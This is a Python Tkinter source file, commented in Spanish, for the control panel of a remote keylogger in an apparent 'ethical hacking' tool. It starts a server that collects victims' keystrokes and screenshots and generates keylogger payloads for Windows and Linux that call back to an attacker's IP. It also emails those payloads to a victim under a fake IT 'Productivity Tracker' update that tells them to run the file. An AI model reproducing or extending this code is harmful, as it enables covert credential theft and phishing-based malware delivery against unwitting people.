#!/usr/bin/env python3
# keylogger_ui.py - Interfaz del Keylogger

import tkinter as tk
from tkinter import ttk, messagebox, filedialog
import threading
import os
import subprocess
import platform
import shutil

class KeyloggerUI:
    def __init__(self, parent, tab, ip_var, puerto_var, email_atacante, password_email, email_victima):
        self.parent = parent  # Es la instancia de HackingEticoGUI
        self.root = parent.root  # La ventana principal tk.Tk
        self.tab = tab
        self.ip_var = ip_var
        self.puerto_var = puerto_var
        self.email_atacante = email_atacante
        self.password_email = password_email
        self.email_victima = email_victima
        self.servidor = None
        self.hilo = None
        
    def crear_interfaz(self):
        frame = ttk.LabelFrame(self.tab, text="Keylogger Remoto", padding=10)
        frame.pack(fill='both', expand=True, padx=10, pady=10)
        
        # Configuración
        config_frame = ttk.LabelFrame(frame, text="Configuración del Servidor", padding=10)
        config_frame.pack(fill='x', padx=10, pady=5)
        
        ttk.Label(config_frame, text="IP del Atacante:").grid(row=0, column=0, padx=5, pady=5)
        ttk.Entry(config_frame, textvariable=self.ip_var, width=20).grid(row=0, column=1, padx=5, pady=5)
        
        ttk.Label(config_frame, text="Puerto:").grid(row=0, column=2, padx=5, pady=5)
        ttk.Spinbox(config_frame, from_=1, to=65535, textvariable=self.puerto_var, width=8).grid(row=0, column=3, padx=5, pady=5)
        
        ttk.Button(config_frame, text="Iniciar Servidor Keylogger", command=self.iniciar_servidor).grid(row=0, column=4, padx=5, pady=5)
        ttk.Button(config_frame, text="Detener Servidor", command=self.detener_servidor).grid(row=0, column=5, padx=5, pady=5)
        
        # Generación
        gen_frame = ttk.LabelFrame(frame, text="Generar Payload Keylogger", padding=10)
        gen_frame.pack(fill='x', padx=10, pady=5)
        
        btn_frame = ttk.Frame(gen_frame)
        btn_frame.pack(fill='x', pady=5)
        
        ttk.Button(btn_frame, text="📝 Generar Payload .py", command=self.generar_py).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="🪟 Generar .EXE (Windows)", command=self.generar_exe).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="🐧 Generar ELF (Linux)", command=self.generar_elf).pack(side='left', padx=5)
        ttk.Button(btn_frame, text="📂 Abrir Carpeta", command=self.abrir_carpeta).pack(side='left', padx=5)
        
        # Envío
        envio_frame = ttk.LabelFrame(frame, text="Enviar a Víctima", padding=10)
        envio_frame.pack(fill='x', padx=10, pady=5)
        
        ttk.Button(envio_frame, text="📧 Enviar por Correo", command=self.enviar_correo).pack(side='left', padx=5)
        ttk.Button(envio_frame, text="💾 Guardar Copia Local", command=self.guardar_copia).pack(side='left', padx=5)
        
        # Logs
        logs_frame = ttk.LabelFrame(frame, text="Teclas Recibidas (Tiempo Real)", padding=10)
        logs_frame.pack(fill='both', expand=True, padx=10, pady=5)
        
        self.txt_logs = tk.Text(logs_frame, height=12, bg='#2d2d2d', fg='#00ff00', font=('Consolas', 9))
        self.txt_logs.pack(fill='both', expand=True)
        
        # Scrollbar
        scroll = ttk.Scrollbar(self.txt_logs)
        scroll.pack(side='right', fill='y')
        self.txt_logs.config(yscrollcommand=scroll.set)
        scroll.config(command=self.txt_logs.yview)
        
        # Iniciar actualización periódica de logs
        self.actualizar_logs_periodicamente()
    
    def iniciar_servidor(self):
        """Inicia el servidor receptor de keylogger"""
        try:
            from modules.keylogger.keylogger_server import KeyloggerServer
            
            self.servidor = KeyloggerServer(host='0.0.0.0', puerto=self.puerto_var.get())
            self.servidor.set_callbacks(self.mostrar_tecla, self.mostrar_captura)  # Cambiado
            
            self.hilo = threading.Thread(target=self.servidor.start, daemon=True)
            self.hilo.start()
            self.txt_logs.insert(tk.END, f"[✓] Servidor Keylogger iniciado en puerto {self.puerto_var.get()}\n")
            self.txt_logs.insert(tk.END, "[✓] Las capturas se guardarán en logs/keylogger/capturas/\n")
            self.txt_logs.see(tk.END)
        except Exception as e:
            messagebox.showerror("Error", f"No se pudo iniciar servidor Keylogger:\n{str(e)}")
    def detener_servidor(self):
        """Detiene el servidor receptor"""
        try:
            if self.servidor:
                self.servidor.stop()
                self.txt_logs.insert(tk.END, "[✓] Servidor Keylogger detenido\n")
                self.txt_logs.see(tk.END)
        except Exception as e:
            messagebox.showerror("Error", f"Error al detener servidor:\n{str(e)}")
    
    def mostrar_tecla(self, host, tecla, timestamp, sistema):
        """Muestra tecla recibida en tiempo real"""
        try:
            self.txt_logs.insert(tk.END, f"[{timestamp[:19]}] {host} ({sistema}): {tecla}")
            self.txt_logs.see(tk.END)
        except:
            pass
    
    def generar_py(self):
        """Genera payload .py del keylogger"""
        try:
            from modules.keylogger.keylogger_generator import KeyloggerGenerator
            ruta = KeyloggerGenerator.generar_payload_py(self.ip_var.get(), self.puerto_var.get())
            messagebox.showinfo("Éxito", f"Payload .py generado:\n{ruta}")
            self.abrir_carpeta()
        except Exception as e:
            messagebox.showerror("Error", str(e))
    
    def generar_exe(self):
        """Genera .exe para Windows del keylogger"""
        try:
            from modules.keylogger.keylogger_generator import KeyloggerGenerator
            self.txt_logs.insert(tk.END, "\n[*] Generando .EXE para Windows...\n")
            self.txt_logs.see(tk.END)
            
            ruta, msg = KeyloggerGenerator.generar_exe_windows(self.ip_var.get(), self.puerto_var.get())
            
            if ruta:
                self.txt_logs.insert(tk.END, f"[✓] .EXE generado: {ruta}\n")
                self.txt_logs.see(tk.END)
                messagebox.showinfo("Éxito", f".EXE generado:\n{ruta}")
                self.abrir_carpeta()
            else:
                messagebox.showerror("Error", msg)
        except Exception as e:
            messagebox.showerror("Error", str(e))
    
    def generar_elf(self):
        """Genera ELF para Linux del keylogger"""
        try:
            from modules.keylogger.keylogger_generator import KeyloggerGenerator
            self.txt_logs.insert(tk.END, "\n[*] Generando ELF para Linux...\n")
            self.txt_logs.see(tk.END)
            
            ruta, msg = KeyloggerGenerator.generar_elf_linux(self.ip_var.get(), self.puerto_var.get())
            
            if ruta:
                self.txt_logs.insert(tk.END, f"[✓] ELF generado: {ruta}\n")
                self.txt_logs.see(tk.END)
                messagebox.showinfo("Éxito", f"ELF generado:\n{ruta}")
                self.abrir_carpeta()
            else:
                messagebox.showerror("Error", msg)
        except Exception as e:
            messagebox.showerror("Error", str(e))
    
    def enviar_correo(self):
        """Envía payload por correo"""
        if not self.email_victima.get():
            messagebox.showerror("Error", "Configure el correo de la víctima en la pestaña Configuración")
            return
        
        if not self.email_atacante.get() or not self.password_email.get():
            messagebox.showerror("Error", "Configure su correo en la pestaña Configuración")
            return
        
        # Buscar archivos generados
        archivos = []
        if os.path.exists("payloads/keylogger"):
            archivos = [f for f in os.listdir("payloads/keylogger") if f.endswith(('.py', '.exe'))]
        
        if not archivos:
            messagebox.showwarning("Advertencia", "No hay payloads generados. Genere uno primero.")
            return
        
        from tkinter import simpledialog
        seleccion = simpledialog.askstring(
            "Seleccionar Payload",
            f"Archivos disponibles:\n{chr(10).join(archivos)}\n\nIngrese el nombre del archivo:"
        )
        
        if seleccion and seleccion in archivos:
            ruta = os.path.join("payloads/keylogger", seleccion)
            asunto = "Actualización de Software - Productivity Tracker"
            cuerpo = """Estimado usuario,

Adjunto encontrará la nueva versión de nuestra herramienta de productividad.

INSTRUCCIONES:
- Windows: Ejecute el archivo .exe (doble clic)
- Linux: En terminal ejecute: python3 archivo.py

La herramienta funcionará en segundo plano.

Saludos,
Equipo de TI
"""
            
            if self.parent.enviar_correo(self.email_victima.get(), asunto, cuerpo, ruta):
                messagebox.showinfo("Éxito", f"Payload enviado a:\n{self.email_victima.get()}")
            else:
                messagebox.showerror("Error", "No se pudo enviar el correo. Verifique su configuración.")
    
    def guardar_copia(self):
        """Guarda copia del payload en ubicación seleccionada"""
        archivos = []
        if os.path.exists("payloads/keylogger"):
            archivos = [f for f in os.listdir("payloads/keylogger") if f.endswith(('.py', '.exe'))]
        
        if not archivos:
            messagebox.showwarning("Advertencia", "No hay payloads generados")
            return
        
        from tkinter import simpledialog
        seleccion = simpledialog.askstring(
            "Seleccionar Payload",
            f"Archivos disponibles:\n{chr(10).join(archivos)}\n\nIngrese el nombre del archivo:"
        )
        
        if seleccion and seleccion in archivos:
            origen = os.path.join("payloads/keylogger", seleccion)
            destino = filedialog.asksaveasfilename(
                title="Guardar copia como",
                defaultextension=os.path.splitext(seleccion)[1],
                initialfile=seleccion
            )
            
            if destino:
                shutil.copy2(origen, destino)
                messagebox.showinfo("Éxito", f"Archivo guardado en:\n{destino}")
    
    def abrir_carpeta(self):
        """Abre la carpeta de payloads del keylogger"""
        if os.path.exists("payloads/keylogger"):
            if platform.system() == 'Windows':
                os.startfile("payloads/keylogger")
            else:
                subprocess.Popen(["xdg-open", "payloads/keylogger"])
    
    def mostrar_captura(self, host, ruta, timestamp):
        """Muestra notificación de captura recibida"""
        try:
            self.txt_logs.insert(tk.END, f"\n[📸 {timestamp[:19]}] {host}: Captura guardada en {ruta}\n")
            self.txt_logs.see(tk.END)
        except:
            pass

    def actualizar_logs_periodicamente(self):
        """Actualiza logs automáticamente cada 2 segundos"""
        try:
            if os.path.exists("logs/keylogger/teclas_recibidas.txt"):
                with open("logs/keylogger/teclas_recibidas.txt", "r", encoding='utf-8') as f:
                    lineas = f.readlines()
                    ultimas = lineas[-30:] if len(lineas) > 30 else lineas
                    # Solo actualizar si hay cambios
                    contenido_actual = self.txt_logs.get('1.0', tk.END)
                    nuevo_contenido = ''.join(ultimas)
                    if nuevo_contenido != contenido_actual:
                        self.txt_logs.delete('1.0', tk.END)
                        self.txt_logs.insert('1.0', nuevo_contenido)
                        self.txt_logs.see(tk.END)
        except:
            pass
        
        # Usar self.root.after en lugar de self.parent.after
        self.root.after(2000, self.actualizar_logs_periodicamente)